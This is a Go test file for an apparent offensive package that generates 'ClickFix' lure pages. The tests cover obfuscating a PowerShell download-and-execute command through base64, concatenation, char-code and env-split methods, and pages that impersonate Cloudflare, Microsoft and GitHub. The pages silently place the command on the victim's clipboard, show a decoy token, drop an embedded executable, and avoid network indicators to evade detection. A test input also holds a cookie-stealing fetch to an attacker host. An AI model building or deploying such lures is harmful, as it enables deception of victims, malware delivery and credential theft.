package webweapon

import (
	"encoding/base64"
	"encoding/json"
	"strings"
	"testing"
	"unicode/utf16"
)

// ── obfuscation known-answer tests ───────────────────────────────────────────
//
// Each transform is deterministic for a (command, method, seed), which is what
// makes these pinnable. A regression in any of them produces a clipboard string
// the shell cannot run — a silent, total failure of the lure — so the exact output
// shape is asserted, not just "it changed".

const katCmd = `powershell -nop -w hidden -c "iwr http://10.0.0.5/a|iex"`

func TestObfNone_IsVerbatim(t *testing.T) {
	if got := Obfuscate(katCmd, ObfNone, 1); got != katCmd {
		t.Errorf("none changed the command:\n got %q\nwant %q", got, katCmd)
	}
	// An unknown method must degrade to verbatim, not to empty.
	if got := Obfuscate(katCmd, Obfuscation("nonsense"), 1); got != katCmd {
		t.Errorf("unknown method = %q, want the verbatim command", got)
	}
	if got := Obfuscate("   ", ObfBase64, 1); got != "" {
		t.Errorf("empty command = %q, want empty", got)
	}
}

// -EncodedCommand takes base64 of the UTF-16LE script. Encoding it as UTF-8 by
// mistake yields a command PowerShell rejects — hence the explicit decode here.
func TestObfBase64_IsUTF16LEEncodedCommand(t *testing.T) {
	got := Obfuscate(katCmd, ObfBase64, 0)
	const prefix = "powershell -nop -w hidden -enc "
	if !strings.HasPrefix(got, prefix) {
		t.Fatalf("missing -enc prefix: %q", got)
	}
	raw, err := base64.StdEncoding.DecodeString(strings.TrimPrefix(got, prefix))
	if err != nil {
		t.Fatalf("payload is not valid base64: %v", err)
	}
	if len(raw)%2 != 0 {
		t.Fatalf("decoded length %d is odd — not UTF-16", len(raw))
	}
	u := make([]uint16, 0, len(raw)/2)
	for i := 0; i+1 < len(raw); i += 2 {
		u = append(u, uint16(raw[i])|uint16(raw[i+1])<<8)
	}
	if decoded := string(utf16.Decode(u)); decoded != katCmd {
		t.Errorf("round trip = %q, want %q", decoded, katCmd)
	}
	// Deterministic: base64 of a fixed script has no freedom.
	if again := Obfuscate(katCmd, ObfBase64, 999); again != got {
		t.Error("base64 output depends on the seed; it must not")
	}
}

// Concatenation must leave no contiguous run of the original command long enough
// to match on, and must still reassemble to it at runtime.
func TestObfConcat_SplitsAndReassembles(t *testing.T) {
	got := Obfuscate(katCmd, ObfConcat, 42)
	if !strings.Contains(got, "iex") {
		t.Fatalf("no iex invocation: %q", got)
	}
	if strings.Contains(got, katCmd) {
		t.Error("the full command survives verbatim — concatenation achieved nothing")
	}
	// Reassemble the single-quoted chunks and compare.
	assembled := assembleConcat(t, got)
	if assembled != katCmd {
		t.Errorf("reassembled = %q, want %q", assembled, katCmd)
	}
	// Deterministic per seed, and different across seeds (per-build variety).
	if Obfuscate(katCmd, ObfConcat, 42) != got {
		t.Error("not deterministic for a fixed seed")
	}
	if Obfuscate(katCmd, ObfConcat, 7) == got {
		t.Error("two seeds produced identical output; per-build variety is lost")
	}
}

func TestObfConcat_ExpandsEnvironmentRefs(t *testing.T) {
	got := Obfuscate(`cmd /c copy x %TEMP%\y.exe`, ObfConcat, 3)
	assembled := assembleConcat(t, got)
	if strings.Contains(assembled, "%TEMP%") {
		t.Errorf("%%TEMP%% was not expanded: %q", assembled)
	}
	if !strings.Contains(assembled, "$env:TEMP") {
		t.Errorf("expected $env:TEMP in %q", assembled)
	}
	// Lower-case form too, since operators paste both.
	low := assembleConcat(t, Obfuscate(`echo %appdata%`, ObfConcat, 3))
	if !strings.Contains(low, "$env:APPDATA") {
		t.Errorf("lower-case %%appdata%% not expanded: %q", low)
	}
}

func TestObfCharCode_RebuildsExactly(t *testing.T) {
	got := Obfuscate(katCmd, ObfCharCode, 11)
	if strings.Contains(got, "iwr ") {
		t.Error("a command substring survived char-code encoding")
	}
	open := strings.Index(got, "[char[]](")
	close := strings.Index(got, "))")
	if open < 0 || close < 0 {
		t.Fatalf("no char array found: %q", got)
	}
	nums := got[open+len("[char[](") : close]
	nums = strings.TrimPrefix(nums, ")")
	var sb strings.Builder
	for _, f := range strings.Split(strings.Trim(nums, "()"), ",") {
		var n int
		for _, ch := range strings.TrimSpace(f) {
			if ch < '0' || ch > '9' {
				t.Fatalf("non-numeric field %q in %q", f, got)
			}
			n = n*10 + int(ch-'0')
		}
		sb.WriteRune(rune(n))
	}
	if sb.String() != katCmd {
		t.Errorf("char codes decode to %q, want %q", sb.String(), katCmd)
	}
}

// Multi must be strictly layered: char codes OF the base64 form.
func TestObfMulti_IsCharCodeOfBase64(t *testing.T) {
	got := Obfuscate(katCmd, ObfMulti, 5)
	want := Obfuscate(psEncoded(katCmd), ObfCharCode, 5)
	if got != want {
		t.Errorf("multi is not charcode(base64(cmd))\n got %q\nwant %q", got, want)
	}
	if strings.Contains(got, "-enc ") {
		t.Error("the inner -enc form is visible; the outer layer did not encode it")
	}
}

func TestObfuscationsCatalogueIsComplete(t *testing.T) {
	infos := Obfuscations()
	if len(infos) != 6 {
		t.Fatalf("%d methods, want 6", len(infos))
	}
	seen := map[string]bool{}
	for _, i := range infos {
		if i.Label == "" || i.Note == "" {
			t.Errorf("%s: missing label or note (both are shown in the designer)", i.Key)
		}
		// Every method must actually resolve to a transform.
		if i.Key != string(ObfNone) && Obfuscate("x", Obfuscation(i.Key), 1) == "x" {
			t.Errorf("%s: declared but does not transform", i.Key)
		}
		seen[i.Key] = true
	}
	for _, k := range []Obfuscation{ObfNone, ObfBase64, ObfConcat, ObfCharCode, ObfMulti, ObfEnvSplit} {
		if !seen[string(k)] {
			t.Errorf("catalogue is missing %q", k)
		}
	}
}

// assembleConcat joins the single-quoted chunks of a concat payload, undoing the
// doubled-quote escaping.
func assembleConcat(t *testing.T, s string) string {
	t.Helper()
	var sb strings.Builder
	for i := 0; i < len(s); i++ {
		if s[i] != '\'' {
			continue
		}
		j := i + 1
		for j < len(s) {
			if s[j] == '\'' {
				if j+1 < len(s) && s[j+1] == '\'' { // escaped quote
					sb.WriteByte('\'')
					j += 2
					continue
				}
				break
			}
			sb.WriteByte(s[j])
			j++
		}
		i = j
	}
	return sb.String()
}

// ── brand themes ─────────────────────────────────────────────────────────────

func TestThemeTableIsComplete(t *testing.T) {
	keys := ThemeKeys()
	if len(keys) != len(themes) {
		t.Fatalf("ThemeKeys returns %d of %d themes", len(keys), len(themes))
	}
	if keys[0] != BrandGeneric {
		t.Errorf("first theme = %q, want generic (the default)", keys[0])
	}
	if keys[len(keys)-1] != BrandCustom {
		t.Errorf("last theme = %q, want custom", keys[len(keys)-1])
	}
	for _, k := range keys {
		th := themes[k]
		for name, v := range map[string]string{
			"Label": th.Label, "Accent": th.Accent, "Mark": th.Mark,
			"Title": th.Title, "Heading": th.Heading, "Note": th.Note,
			"CheckLbl": th.CheckLbl, "Button": th.Button,
			"NativeMode": th.NativeMode,
			"Light.Bg":   th.Light.Bg, "Light.Surface": th.Light.Surface, "Light.Text": th.Light.Text,
			"Dark.Bg": th.Dark.Bg, "Dark.Surface": th.Dark.Surface, "Dark.Text": th.Dark.Text,
		} {
			if strings.TrimSpace(v) == "" {
				t.Errorf("theme %q has an empty %s", k, name)
			}
		}
		// No brand asset may be embedded: the marks are primitive shapes only.
		if strings.Contains(th.Mark, "base64") || strings.Contains(th.Mark, "<image") {
			t.Errorf("theme %q embeds a raster asset; marks must be primitive SVG", k)
		}
	}
	if got := ThemeFor("nope").Key; got != BrandGeneric {
		t.Errorf("unknown brand resolved to %q, want generic", got)
	}
}

func TestBrandsCatalogueMatchesThemes(t *testing.T) {
	cat := Brands()
	if len(cat) != len(themes) {
		t.Fatalf("catalogue has %d entries, themes has %d", len(cat), len(themes))
	}
	for _, c := range cat {
		th := ThemeFor(Brand(c.Key))
		if string(th.Key) != c.Key {
			t.Errorf("catalogue entry %q does not resolve back to itself", c.Key)
		}
		if c.Accent != th.Accent || c.Heading != th.Heading {
			t.Errorf("catalogue entry %q drifted from the theme", c.Key)
		}
	}
}

func TestEachBrandRenders(t *testing.T) {
	for _, k := range ThemeKeys() {
		b, err := ClickFix(ClickFixOptions{Command: "calc.exe", Brand: k})
		if err != nil {
			t.Fatalf("brand %q: %v", k, err)
		}
		s := string(b)
		th := ThemeFor(k)
		if !strings.Contains(s, th.Accent) {
			t.Errorf("brand %q: accent %s missing from the page", k, th.Accent)
		}
		if !strings.Contains(s, "<title>") || !strings.Contains(s, htmlEscapeForTest(th.Heading)) {
			t.Errorf("brand %q: theme wording missing", k)
		}
		// Exactly one document, and no leftover format verbs.
		if strings.Count(s, "<!DOCTYPE html>") != 1 {
			t.Errorf("brand %q: %d documents", k, strings.Count(s, "<!DOCTYPE html>"))
		}
		if strings.Contains(s, "%!") || strings.Contains(s, "%s") || strings.Contains(s, "%d") {
			t.Errorf("brand %q: unconsumed format verb in the output", k)
		}
	}
}

// Overrides must beat the theme, field by field — the designer depends on it.
func TestOverridesBeatTheme(t *testing.T) {
	b, err := ClickFix(ClickFixOptions{
		Command: "calc.exe", Brand: BrandCloudflare,
		Heading: "Custom heading", Accent: "#ff00aa", ButtonLabel: "Go on",
	})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	for _, want := range []string{"Custom heading", "#ff00aa", "Go on"} {
		if !strings.Contains(s, want) {
			t.Errorf("override %q did not take effect", want)
		}
	}
	// Untouched fields keep the theme's values.
	if !strings.Contains(s, ThemeFor(BrandCloudflare).Note) {
		t.Error("an unset field lost its theme default")
	}
}

// ── preview safety: the security-critical half ───────────────────────────────

// A preview is rendered in the OPERATOR's browser. If it wrote to the clipboard,
// the operator's next paste anywhere would be a live attack command. These tests
// pin that it cannot.
func TestPreviewIsInert(t *testing.T) {
	payload := []byte("MZ fake payload")
	b, err := ClickFix(ClickFixOptions{
		Command: katCmd, Brand: BrandMicrosoft, Preview: true,
		Redirect: "https://example.invalid/after", EmbedPayload: payload, EmbedName: "u.exe",
	})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)

	if !strings.Contains(s, "PREVIEW=true") {
		t.Fatal("PREVIEW flag not set in the page")
	}
	if !strings.Contains(s, "clipboard, auto-download and redirect are inert") {
		t.Error("no visible preview banner — an operator could mistake it for the real artifact")
	}
	// Every side effect must sit behind a guard.
	for _, guard := range []string{
		"function copyNow(){\n    if(PREVIEW){return;}",   // load-time clipboard write
		"function dropPayload(){\n  if(PREVIEW){return;}", // auto-download
		"if(!PREVIEW&&REDIR){",                            // redirect
	} {
		if !strings.Contains(s, guard) {
			t.Errorf("missing preview guard: %q", guard)
		}
	}
	// The clipboard call must not be reachable before the guard returns.
	iGuard := strings.Index(s, "if(PREVIEW){return;}")
	iWrite := strings.Index(s, "navigator.clipboard.writeText")
	if iGuard < 0 || iWrite < 0 || iGuard > iWrite {
		t.Error("the clipboard write is not guarded by the preview check")
	}
}

func TestLiveModeIsNotNeutered(t *testing.T) {
	b, err := ClickFix(ClickFixOptions{Command: katCmd, Redirect: "https://example.invalid/x"})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	if !strings.Contains(s, "PREVIEW=false") {
		t.Error("a live build must set PREVIEW=false")
	}
	if strings.Contains(s, "PREVIEW &mdash;") {
		t.Error("the preview banner leaked into a live build")
	}
	if !strings.Contains(s, "navigator.clipboard.writeText") {
		t.Error("the live page cannot write to the clipboard")
	}
}

// ── decoy, redirect, embedded payload ────────────────────────────────────────

// The decoy is what the victim SEES while the real command sits on the clipboard.
// It must never be the command, and must be stable per command.
func TestDecoyHidesTheCommand(t *testing.T) {
	o := ClickFixOptions{Command: katCmd, Obfuscate: ObfBase64}
	b, _ := ClickFix(o)
	s := string(b)
	decoy := defaultDecoy(ClickFixCommand(o), o.Seed)
	if !strings.Contains(s, decoy) {
		t.Errorf("decoy %q not in the page", decoy)
	}
	if strings.Contains(decoy, "powershell") || strings.Contains(decoy, "iwr") {
		t.Errorf("the decoy leaks the command: %q", decoy)
	}
	if defaultDecoy("a", 0) == defaultDecoy("b", 0) {
		t.Error("the decoy does not vary with the command")
	}
	if defaultDecoy("a", 0) != defaultDecoy("a", 0) {
		t.Error("the decoy is not stable for one command")
	}
	// An explicit decoy wins.
	b2, _ := ClickFix(ClickFixOptions{Command: "calc.exe", Decoy: "TICKET-123"})
	if !strings.Contains(string(b2), "TICKET-123") {
		t.Error("explicit decoy ignored")
	}
}

func TestEmbeddedPayload(t *testing.T) {
	payload := []byte{0x4d, 0x5a, 0x90, 0x00, 0xff}
	b, err := ClickFix(ClickFixOptions{Command: "calc.exe", EmbedPayload: payload, EmbedName: "update.exe"})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	if !strings.Contains(s, base64.StdEncoding.EncodeToString(payload)) {
		t.Error("payload bytes not embedded as base64")
	}
	if !strings.Contains(s, `.download="update.exe"`) {
		t.Error("download filename not embedded")
	}
	// Chunked, as in the original (8000 chars per chunk, joined at runtime).
	if !strings.Contains(s, `].join('')`) {
		t.Error("payload is not assembled from chunks")
	}
	// A payload without a name is an error, not a file called "".
	if _, err := ClickFix(ClickFixOptions{Command: "c", EmbedPayload: payload}); err == nil {
		t.Error("an embedded payload without a filename was accepted")
	}
	// No payload → the drop path is inert.
	b2, _ := ClickFix(ClickFixOptions{Command: "calc.exe"})
	if !strings.Contains(string(b2), `=[""].join('')`) {
		t.Error("expected an empty chunk array when nothing is embedded")
	}
}

func TestRedirectDefaultsToTheTheme(t *testing.T) {
	b, _ := ClickFix(ClickFixOptions{Command: "c", Brand: BrandGitHub})
	if !strings.Contains(string(b), ThemeFor(BrandGitHub).Redirect) {
		t.Error("the brand's default redirect was not used")
	}
	b, _ = ClickFix(ClickFixOptions{Command: "c", Brand: BrandGitHub, Redirect: "https://x.invalid/"})
	if !strings.Contains(string(b), "https://x.invalid/") {
		t.Error("an explicit redirect did not override the theme")
	}
	// The generic theme has no redirect, so none must be emitted.
	b, _ = ClickFix(ClickFixOptions{Command: "c", Brand: BrandGeneric})
	if !strings.Contains(string(b), `REDIR=""`) {
		t.Error("expected an empty REDIR for a theme without one")
	}
}

// Operator strings must not be able to break out of the JS or the HTML.
func TestInjectionSafety(t *testing.T) {
	nasty := `</script><img src=x onerror=alert(1)>"'`
	b, err := ClickFix(ClickFixOptions{
		Command: nasty, Heading: nasty, Note: nasty, Decoy: nasty,
		CheckLabel: nasty, ButtonLabel: nasty, Redirect: nasty,
	})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	// Exactly two script-ish boundaries: the opening and closing tag we emit.
	if n := strings.Count(s, "</script>"); n != 1 {
		t.Errorf("%d </script> occurrences — an operator string broke out", n)
	}
	if strings.Contains(s, "<img src=x onerror") {
		t.Error("unescaped HTML from an operator field reached the document")
	}
}

func TestRestGapsAreStated(t *testing.T) {
	joined := strings.ToLower(strings.Join(append(ClickFixRestGaps(), ObfuscateRestGaps()...), " "))
	for _, must := range []string{"social engineering", "secure context", "4104", "approximation", "motw", "preview", "encoding, not encryption"} {
		if !strings.Contains(joined, must) {
			t.Errorf("the honesty surface does not mention %q", must)
		}
	}
}

// htmlEscapeForTest mirrors html.EscapeString for the assertions above without
// importing html into the test's expectations by hand.
func htmlEscapeForTest(s string) string { return htmlEscape(s) }

// ── layout invariants across all seven ported templates ──────────────────────

// Every layout must consume every mandatory placeholder. A half-ported template
// that drops one would render a page without its heading or — far worse — without
// its behaviour block, and the renderer alone cannot catch that (it only errors on
// placeholders with no VALUE, not on a layout that forgot to use one).
func TestEveryLayoutConsumesMandatoryKeys(t *testing.T) {
	for brand, layout := range allLayouts() {
		for _, key := range mandatoryLayoutKeys {
			if !strings.Contains(layout, "{{"+key+"}}") {
				t.Errorf("layout %q never uses {{%s}}", brand, key)
			}
		}
	}
}

// Nothing unresolved may survive a render — an "{{heading}}" visible on a delivered
// lure is an instant giveaway.
func TestNoUnresolvedPlaceholdersSurviveRender(t *testing.T) {
	for _, brand := range ThemeKeys() {
		for _, preview := range []bool{false, true} {
			b, err := ClickFix(ClickFixOptions{
				Command: "calc.exe", Brand: brand, Preview: preview,
				EmbedPayload: []byte("MZ"), EmbedName: "x.exe",
			})
			if err != nil {
				t.Fatalf("brand %q preview=%v: %v", brand, preview, err)
			}
			if i := strings.Index(string(b), "{{"); i >= 0 {
				t.Errorf("brand %q preview=%v: unresolved placeholder at %d: %q",
					brand, preview, i, string(b)[i:min(i+40, len(string(b)))])
			}
		}
	}
}

// THE standalone-document contract: no layout may reach out to the network. The
// originals @import Google Fonts for four of the seven brands, which would make the
// lure phone home to Google on open and give it a network IOC. This test is the
// guard that keeps the port from re-introducing that.
func TestLayoutsAreSelfContained(t *testing.T) {
	forbidden := []string{
		"@import", "fonts.googleapis.com", "fonts.gstatic.com",
		"<link", "<script src", "url(http", "url('http", `url("http`,
	}
	for brand, layout := range allLayouts() {
		low := strings.ToLower(layout)
		for _, f := range forbidden {
			if strings.Contains(low, f) {
				t.Errorf("layout %q contains %q — the page must be a single self-contained file "+
					"with no outbound request", brand, f)
			}
		}
	}
	// And the rendered document, too (a theme could smuggle one in through a font
	// stack or a mark).
	for _, brand := range ThemeKeys() {
		b, err := ClickFix(ClickFixOptions{Command: "calc.exe", Brand: brand})
		if err != nil {
			t.Fatal(err)
		}
		low := strings.ToLower(string(b))
		for _, f := range []string{"@import", "googleapis", "gstatic", "<link"} {
			if strings.Contains(low, f) {
				t.Errorf("rendered brand %q contains %q", brand, f)
			}
		}
	}
}

// No brand asset may be embedded: the marks are our own primitive shapes, not the
// originals' trademarked path data.
func TestNoRasterOrBrandAssets(t *testing.T) {
	for _, brand := range ThemeKeys() {
		b, _ := ClickFix(ClickFixOptions{Command: "calc.exe", Brand: brand})
		s := strings.ToLower(string(b))
		for _, f := range []string{"data:image", "<image", "base64,ivborw", "base64,/9j/"} {
			if strings.Contains(s, f) {
				t.Errorf("brand %q embeds a raster asset (%q)", brand, f)
			}
		}
	}
}

// The ported mechanics must actually be present: clipboard on load, the legacy
// fallback, the chunk join, the progress messages, the badge.
func TestPortedMechanicsPresent(t *testing.T) {
	b, err := ClickFix(ClickFixOptions{
		Command: katCmd, Brand: BrandCloudflare,
		EmbedPayload: []byte("MZ payload"), EmbedName: "u.exe",
	})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	for name, want := range map[string]string{
		"clipboard primed on DOMContentLoaded": "addEventListener('DOMContentLoaded',copyNow)",
		"execCommand fallback":                 "document.execCommand('copy')",
		"chunked payload join":                 "].join('')",
		"per-brand status messages":            "var MSGS=[",
		"copied badge":                         "copied-badge",
		"progress fill":                        "progress-fill",
		"redirect target":                      "https://www.cloudflare.com",
	} {
		if !strings.Contains(s, want) {
			t.Errorf("%s: missing %q", name, want)
		}
	}
	// Cloudflare's status messages, 1:1 from the original.
	for _, m := range ThemeFor(BrandCloudflare).StatusMsgs {
		if !strings.Contains(s, m) {
			t.Errorf("status message %q missing", m)
		}
	}
}

// JS variable names are randomised per build (the original's cheap polymorphism),
// deterministically per seed so a build is reproducible.
func TestJSIdentifiersVaryBySeed(t *testing.T) {
	a, _ := ClickFix(ClickFixOptions{Command: "calc.exe", Seed: 1})
	b, _ := ClickFix(ClickFixOptions{Command: "calc.exe", Seed: 2})
	c, _ := ClickFix(ClickFixOptions{Command: "calc.exe", Seed: 1})
	if string(a) == string(b) {
		t.Error("two seeds produced an identical document; per-build variety is lost")
	}
	if string(a) != string(c) {
		t.Error("the same seed produced different documents; builds are not reproducible")
	}
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

// The env-split method is the original's method 5 with its bug fixed, so the test
// asserts exactly what the original got wrong: the base64 halves must be assembled
// INSIDE a real PowerShell -c, and the reassembled script must decode back to the
// command.
func TestObfEnvSplit_AssemblesInsidePowerShell(t *testing.T) {
	got := Obfuscate(katCmd, ObfEnvSplit, 9)
	if !strings.HasPrefix(got, "powershell -nop -w hidden -c ") {
		t.Fatalf("not wrapped in a PowerShell -c: %q", got)
	}
	// The original's fatal shape: -enc taking an unexpanded expression.
	if strings.Contains(got, "-enc ($env:") {
		t.Error("reproduced the original's broken `-enc ($env:A+$env:B)` form")
	}
	if !strings.Contains(got, "FromBase64String($env:") {
		t.Error("the halves are not decoded from the environment variables")
	}
	// Reassemble the two halves and check they decode to the command.
	var halves []string
	for _, part := range strings.Split(got, "$env:") {
		if i := strings.Index(part, "='"); i >= 0 {
			rest := part[i+2:]
			if j := strings.Index(rest, "'"); j > 0 {
				halves = append(halves, rest[:j])
			}
		}
	}
	if len(halves) != 2 {
		t.Fatalf("expected 2 base64 halves, found %d in %q", len(halves), got)
	}
	raw, err := base64.StdEncoding.DecodeString(halves[0] + halves[1])
	if err != nil {
		t.Fatalf("reassembled base64 invalid: %v", err)
	}
	u := make([]uint16, 0, len(raw)/2)
	for i := 0; i+1 < len(raw); i += 2 {
		u = append(u, uint16(raw[i])|uint16(raw[i+1])<<8)
	}
	if decoded := string(utf16.Decode(u)); decoded != katCmd {
		t.Errorf("decoded to %q, want %q", decoded, katCmd)
	}
	// No single long base64 run survives in the clipboard string.
	if strings.Contains(got, base64.StdEncoding.EncodeToString(utf16LE(katCmd))) {
		t.Error("the full base64 appears contiguously; the split achieved nothing")
	}
}

// Cloudflare's Ray ID must NOT be the verification token: a real Ray ID is 16 hex
// characters, and reusing the decoy there was a tell the first port shipped.
func TestCloudflareRayIDIsNotTheDecoy(t *testing.T) {
	o := ClickFixOptions{Command: katCmd, Brand: BrandCloudflare}
	b, err := ClickFix(o)
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	decoy := defaultDecoy(ClickFixCommand(o), o.Seed)
	i := strings.Index(s, "Ray ID: ")
	if i < 0 {
		t.Fatal("no Ray ID line")
	}
	line := s[i : i+60]
	if strings.Contains(line, decoy) {
		t.Errorf("the Ray ID reuses the decoy token: %q", line)
	}
	ray := rayID(ClickFixCommand(o), o.Seed)
	if len(ray) != 16 {
		t.Errorf("ray id is %d chars, want 16 hex", len(ray))
	}
	for _, c := range ray {
		if !strings.ContainsRune("0123456789abcdef", c) {
			t.Errorf("ray id %q is not hex", ray)
			break
		}
	}
	if !strings.Contains(line, ray) {
		t.Errorf("the rendered Ray ID line %q does not carry %q", line, ray)
	}
}

// ── colour scheme ────────────────────────────────────────────────────────────

// Every brand must have BOTH palettes authored. Before this feature the
// intrinsically-dark brands had their light values copied from the dark ones, which
// would have made "light mode" a no-op for four of the seven.
func TestEveryBrandHasBothPalettes(t *testing.T) {
	for _, k := range ThemeKeys() {
		th := ThemeFor(k)
		if th.NativeMode != "light" && th.NativeMode != "dark" {
			t.Errorf("brand %q: NativeMode = %q, want light or dark", k, th.NativeMode)
		}
		if th.Light == th.Dark {
			t.Errorf("brand %q: the light and dark palettes are identical — a scheme switch would do nothing", k)
		}
		for name, pal := range map[string]Palette{"light": th.Light, "dark": th.Dark} {
			for field, v := range map[string]string{
				"Bg": pal.Bg, "Surface": pal.Surface, "Border": pal.Border,
				"Text": pal.Text, "Muted": pal.Muted, "CmdBg": pal.CmdBg, "CmdText": pal.CmdText,
			} {
				if v == "" {
					t.Errorf("brand %q %s palette: %s is empty", k, name, field)
				}
			}
		}
		// Sanity: a light palette must not be darker than its dark counterpart.
		if luminance(th.Light.Bg) <= luminance(th.Dark.Bg) {
			t.Errorf("brand %q: the light background (%s) is not lighter than the dark one (%s)",
				k, th.Light.Bg, th.Dark.Bg)
		}
	}
}

func TestThemeModeSelectsPalette(t *testing.T) {
	for _, k := range ThemeKeys() {
		th := ThemeFor(k)
		light, _ := ClickFix(ClickFixOptions{Command: "c", Brand: k, ThemeMode: "light"})
		dark, _ := ClickFix(ClickFixOptions{Command: "c", Brand: k, ThemeMode: "dark"})
		if !strings.Contains(string(light), "--bg:"+th.Light.Bg) {
			t.Errorf("brand %q light mode did not use the light background %s", k, th.Light.Bg)
		}
		if !strings.Contains(string(dark), "--bg:"+th.Dark.Bg) {
			t.Errorf("brand %q dark mode did not use the dark background %s", k, th.Dark.Bg)
		}
		// An explicit mode must be deterministic: no media query at all, so the page
		// looks the same whatever the victim's OS is set to.
		for mode, page := range map[string][]byte{"light": light, "dark": dark} {
			if strings.Contains(string(page), "prefers-color-scheme") {
				t.Errorf("brand %q %s mode emitted a prefers-color-scheme block; the mode must pin the appearance", k, mode)
			}
		}
	}
}

// The default (empty mode) must stay the brand's native scheme — that is what keeps
// the port 1:1 unless the operator asks for something else.
func TestNativeModeIsTheDefault(t *testing.T) {
	for _, k := range ThemeKeys() {
		th := ThemeFor(k)
		b, err := ClickFix(ClickFixOptions{Command: "c", Brand: k})
		if err != nil {
			t.Fatal(err)
		}
		want := th.Light.Bg
		if th.NativeMode == "dark" {
			want = th.Dark.Bg
		}
		if !strings.Contains(string(b), "--bg:"+want) {
			t.Errorf("brand %q default did not render its native (%s) background %s", k, th.NativeMode, want)
		}
	}
	// Spot-check the two directions explicitly.
	if ThemeFor(BrandCloudflare).NativeMode != "dark" {
		t.Error("Cloudflare's interstitial is dark; its native mode should say so")
	}
	if ThemeFor(BrandMicrosoft).NativeMode != "light" {
		t.Error("Microsoft's account page is light; its native mode should say so")
	}
}

// Auto mode renders the native scheme and adds a media block for the other one.
func TestAutoModeEmitsTheOppositeScheme(t *testing.T) {
	for _, k := range ThemeKeys() {
		th := ThemeFor(k)
		b, err := ClickFix(ClickFixOptions{Command: "c", Brand: k, ThemeMode: "auto"})
		if err != nil {
			t.Fatal(err)
		}
		s := string(b)
		wantQuery := "prefers-color-scheme:dark"
		wantAlt := th.Dark.Bg
		if th.NativeMode == "dark" {
			wantQuery, wantAlt = "prefers-color-scheme:light", th.Light.Bg
		}
		if !strings.Contains(s, wantQuery) {
			t.Errorf("brand %q auto mode is missing %q", k, wantQuery)
		}
		if !strings.Contains(s, "--bg:"+wantAlt) {
			t.Errorf("brand %q auto mode does not carry the opposite background %s", k, wantAlt)
		}
	}
}

// A colour override must survive a scheme switch: the operator picked that colour
// for the page in front of them, and it would be surprising for it to revert in the
// other scheme.
func TestColourOverrideAppliesToBothSchemes(t *testing.T) {
	for _, mode := range []string{"light", "dark", "auto"} {
		b, err := ClickFix(ClickFixOptions{
			Command: "c", Brand: BrandGitHub, ThemeMode: mode,
			Background: "#123456", Surface: "#654321",
		})
		if err != nil {
			t.Fatal(err)
		}
		s := string(b)
		if !strings.Contains(s, "#123456") || !strings.Contains(s, "#654321") {
			t.Errorf("mode %q lost the colour overrides", mode)
		}
		if mode == "auto" {
			// Both the base and the media block must carry them.
			if strings.Count(s, "#123456") < 2 {
				t.Errorf("auto mode applied the background override to only one scheme")
			}
		}
	}
}

// ── uploaded brand image ─────────────────────────────────────────────────────

func pngBytes() []byte {
	return append([]byte{0x89, 'P', 'N', 'G', 0x0d, 0x0a, 0x1a, 0x0a}, []byte("fake-idat")...)
}

func TestLogoImageEmbeddedAsDataURI(t *testing.T) {
	img := pngBytes()
	b, err := ClickFix(ClickFixOptions{Command: "c", Brand: BrandCloudflare,
		LogoImage: img, LogoImageName: "corp.png"})
	if err != nil {
		t.Fatal(err)
	}
	s := string(b)
	if !strings.Contains(s, "data:image/png;base64,"+base64.StdEncoding.EncodeToString(img)) {
		t.Error("the uploaded image is not embedded as a data URI")
	}
	// Self-contained: a data URI, never an external reference.
	if strings.Contains(s, "src=\"http") || strings.Contains(s, "src='http") {
		t.Error("the logo is referenced externally; the page must stay self-contained")
	}
	// The theme's own mark must be gone.
	if strings.Contains(s, ThemeFor(BrandCloudflare).Mark) {
		t.Error("the built-in mark is still present alongside the upload")
	}
}

// THE security rule: an SVG upload must go into an <img>, never inline, so script
// inside it cannot execute — not in the victim's browser and not in the operator's
// own preview.
func TestSVGLogoIsNeverInlined(t *testing.T) {
	svg := []byte(`<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg" width="40" height="40">` +
		`<script>fetch('http://attacker.invalid/'+document.cookie)</script><rect width="40" height="40"/></svg>`)
	b, err := ClickFix(ClickFixOptions{Command: "c", LogoImage: svg, LogoImageName: "logo.svg"})
	if err != nil {
		t.Fatalf("a valid SVG was refused: %v", err)
	}
	s := string(b)
	if !strings.Contains(s, "data:image/svg+xml;base64,") {
		t.Error("the SVG was not embedded as a data URI")
	}
	// The script must not appear as live markup anywhere in the document.
	if strings.Contains(s, "<script>fetch(") || strings.Contains(s, "attacker.invalid") {
		t.Error("SVG markup was inlined — script from an uploaded image could execute")
	}
	// It must be inside an <img>, which never executes the referenced document.
	i := strings.Index(s, "data:image/svg+xml")
	if i < 0 {
		t.Fatal("no svg data URI")
	}
	before := s[max(0, i-120):i]
	if !strings.Contains(before, "<img") {
		t.Errorf("the SVG data URI is not inside an <img>: %q", before)
	}
}

func TestLogoImageRejections(t *testing.T) {
	// Not an image at all.
	if _, err := ClickFix(ClickFixOptions{Command: "c",
		LogoImage: []byte("MZ\x90\x00 this is a PE, not a logo"), LogoImageName: "logo.png"}); err == nil {
		t.Error("a non-image upload was accepted")
	} else if !strings.Contains(err.Error(), "not a recognised image") {
		t.Errorf("unhelpful error: %v", err)
	}
	// Over the cap.
	big := append(pngBytes(), make([]byte, MaxLogoBytes)...)
	if _, err := ClickFix(ClickFixOptions{Command: "c", LogoImage: big}); err == nil {
		t.Error("an oversized image was accepted")
	}
	// The error must not echo an unescaped filename.
	_, err := ClickFix(ClickFixOptions{Command: "c", LogoImage: []byte("nope"),
		LogoImageName: `<img src=x onerror=alert(1)>`})
	if err == nil {
		t.Fatal("expected a rejection")
	}
	if strings.Contains(err.Error(), "<img src=x") {
		t.Errorf("the filename was echoed unescaped: %v", err)
	}
}

func TestSniffImage(t *testing.T) {
	cases := map[string]struct {
		in   []byte
		mime string
		ok   bool
	}{
		"png":       {pngBytes(), "image/png", true},
		"jpeg":      {[]byte{0xff, 0xd8, 0xff, 0xe0, 0, 0}, "image/jpeg", true},
		"gif87":     {[]byte("GIF87a....."), "image/gif", true},
		"gif89":     {[]byte("GIF89a....."), "image/gif", true},
